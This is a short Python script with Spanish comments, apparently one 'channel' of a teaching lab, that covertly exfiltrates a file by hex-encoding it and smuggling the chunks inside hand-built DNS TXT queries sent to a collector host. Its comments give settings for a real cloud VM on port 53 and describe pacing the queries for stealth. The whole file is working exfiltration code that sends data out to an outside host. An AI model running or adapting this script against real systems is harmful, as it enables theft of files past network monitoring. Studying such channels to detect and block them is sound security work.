#!/usr/bin/env python3
"""emisor.py — Canal 3: exfiltración escondida en consultas DNS

El archivo viaja convertido a hexadecimal, repartido en etiquetas de
consultas DNS:  04.a3f9c21b...xx.salida.zone
Jamás hay una conexión directa al colector: "solo es DNS".

Prueba en tu máquina:   python3 emisor.py
Contra la VM en GCP:    edita BUZON con la IP externa y PUERTO = 53
"""
import random
import socket
import struct
import time

BUZON = "127.0.0.1"        # ← en GCP: IP externa de tu VM colectora
PUERTO = 5353              # ← en la VM real: 53
ZONA = "salida.zone"       # zona simulada (con dominio real: tudominio.com)
ARCHIVO = "tesoro.txt"


def lanzar_consulta(nombre):
    """Arma a mano un paquete DNS mínimo (pregunta tipo TXT) y lo envía por UDP."""
    identificador = random.randint(0, 65535)
    cabecera = struct.pack(">HHHHHH", identificador, 0x0100, 1, 0, 0, 0)
    etiquetas = b"".join(bytes([len(p)]) + p.encode() for p in nombre.split(".")) + b"\x00"
    paquete = cabecera + etiquetas + struct.pack(">HH", 16, 1)   # TXT / IN
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as udp:
        udp.sendto(paquete, (BUZON, PUERTO))


texto_hex = open(ARCHIVO, "rb").read().hex()
trozos = [texto_hex[i:i + 50] for i in range(0, len(texto_hex), 50)]

print(f"[*] {ARCHIVO} saldrá en {len(trozos)} consultas DNS hacia {BUZON}:{PUERTO}…")
for numero, trozo in enumerate(trozos):
    lanzar_consulta(f"{numero:02d}.{trozo}.{ZONA}")
    time.sleep(0.4)                      # el sigilo no tiene prisa
lanzar_consulta(f"ff.{len(trozos)}.{ZONA}")     # marca de cierre
print("[+] terminé — y nunca abrí una conexión con el buzón")
